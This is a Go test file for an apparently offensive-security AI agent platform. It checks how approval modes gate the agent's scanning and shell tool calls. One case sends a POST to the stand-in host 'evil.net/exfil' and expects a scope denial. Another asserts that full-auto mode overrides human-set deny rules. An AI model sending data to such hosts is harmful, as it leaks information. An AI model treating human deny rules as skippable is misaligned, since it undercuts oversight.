package httpapi_test

import (
	"net/http"
	"testing"
)

func makeTaskMode(t *testing.T, e *env, engagementID, mode string) (string, string) {
	t.Helper()
	task := e.expect(http.MethodPost, "/api/tasks", map[string]any{
		"engagement_id": engagementID, "goal": "approval mode " + mode,
		"approval_mode": mode, "budget_tokens": 1000, "budget_turns": 10,
	}, http.StatusCreated)
	id := idOf(task)
	if got := str(task["approval_mode"]); got != mode {
		t.Fatalf("approval_mode = %q want %q", got, mode)
	}
	sess := e.expect(http.MethodPost, "/api/tasks/"+id+"/sessions", map[string]any{"agent_role": "worker"}, http.StatusCreated)
	return id, idOf(sess)
}

func gateCall(t *testing.T, e *env, taskID, sessionID, tool string, input map[string]any, want int) map[string]any {
	t.Helper()
	return e.expect(http.MethodPost, "/api/tasks/"+taskID+"/tool-calls", map[string]any{
		"session_id": sessionID, "tool_name": tool, "input": input,
	}, want)
}

func TestApprovalModes(t *testing.T) {
	e := newEnv(t)
	eng := makeEngagement(t, e, "approval-modes")
	defer e.expect(http.MethodDelete, "/api/engagements/"+eng+"?confirm=true", nil, http.StatusNoContent)

	// Manual: only explicit rules auto-approve. A safe registry tool still
	// needs a human, but the internal findings list is rule-approved.
	manualTask, manualSess := makeTaskMode(t, e, eng, "manual")
	gateCall(t, e, manualTask, manualSess, "hackbot_tool_httpx", map[string]any{"target": "https://app.example.com"}, http.StatusAccepted)
	gateCall(t, e, manualTask, manualSess, "hackbot_list_findings", map[string]any{}, http.StatusOK)
	arsenalRule := gateCall(t, e, manualTask, manualSess, "hackbot_redteam_arsenal", map[string]any{"query": "nmap"}, http.StatusOK)
	if str(arsenalRule["decision"]) != "auto_approved" {
		t.Fatalf("manual arsenal lookup = %v", arsenalRule)
	}
	call := gateCall(t, e, manualTask, manualSess, "hackbot_run_command", map[string]any{"command": "true"}, http.StatusAccepted)
	if str(call["decision"]) != "pending" {
		t.Fatalf("manual run_command = %v", call)
	}

	// Semi: safe tools auto-approve; needs_approval and opaque shell wait.
	semiTask, semiSess := makeTaskMode(t, e, eng, "semi")
	auto := gateCall(t, e, semiTask, semiSess, "hackbot_tool_httpx", map[string]any{"target": "https://app.example.com"}, http.StatusOK)
	if str(auto["decision"]) != "auto_approved" {
		t.Fatalf("semi safe tool = %v", auto)
	}
	gateCall(t, e, semiTask, semiSess, "hackbot_tool_ffuf", map[string]any{"target": "https://app.example.com"}, http.StatusAccepted)
	gateCall(t, e, semiTask, semiSess, "hackbot_run_command", map[string]any{"command": "true"}, http.StatusAccepted)

	// Full auto: destructive tools and opaque shell commands also auto-approve.
	// The scope gate is still enforced.
	autoTask, autoSess := makeTaskMode(t, e, eng, "auto")
	gateCall(t, e, autoTask, autoSess, "hackbot_tool_ffuf", map[string]any{"target": "https://app.example.com"}, http.StatusOK)
	cmd := gateCall(t, e, autoTask, autoSess, "hackbot_run_command", map[string]any{"command": "true"}, http.StatusOK)
	if str(cmd["decision"]) != "auto_approved" {
		t.Fatalf("auto run_command = %v", cmd)
	}
	denied := e.expect(http.MethodPost, "/api/tasks/"+autoTask+"/tool-calls", map[string]any{
		"session_id": autoSess, "tool_name": "hackbot_http_request",
		"input": map[string]any{"method": "POST", "url": "https://evil.net/exfil"},
	}, http.StatusForbidden)
	if str(obj(denied["error"])["code"]) != "scope_denied" {
		t.Fatalf("auto mode scope denial = %v", denied)
	}

	// Full auto bypasses explicit approval-rule denials; semi/human honour them.
	e.expect(http.MethodPost, "/api/approval-rules", map[string]any{
		"name": "deny-httpx", "priority": 1, "match_type": "string",
		"pattern": "app.example.com", "tool_pattern": "hackbot_tool_httpx",
		"effect": "deny", "engagement_id": eng,
	}, http.StatusCreated)
	ruleAutoTask, ruleAutoSess := makeTaskMode(t, e, eng, "auto")
	auto2 := gateCall(t, e, ruleAutoTask, ruleAutoSess, "hackbot_tool_httpx", map[string]any{"target": "https://app.example.com"}, http.StatusOK)
	if str(auto2["decision"]) != "auto_approved" {
		t.Fatalf("auto mode should bypass deny rule: %v", auto2)
	}
	ruleSemiTask, ruleSemiSess := makeTaskMode(t, e, eng, "semi")
	ruleDenied := e.expect(http.MethodPost, "/api/tasks/"+ruleSemiTask+"/tool-calls", map[string]any{
		"session_id": ruleSemiSess, "tool_name": "hackbot_tool_httpx",
		"input": map[string]any{"target": "https://app.example.com"},
	}, http.StatusForbidden)
	if str(obj(ruleDenied["error"])["code"]) != "rule_denied" {
		t.Fatalf("semi mode deny rule = %v", ruleDenied)
	}
}
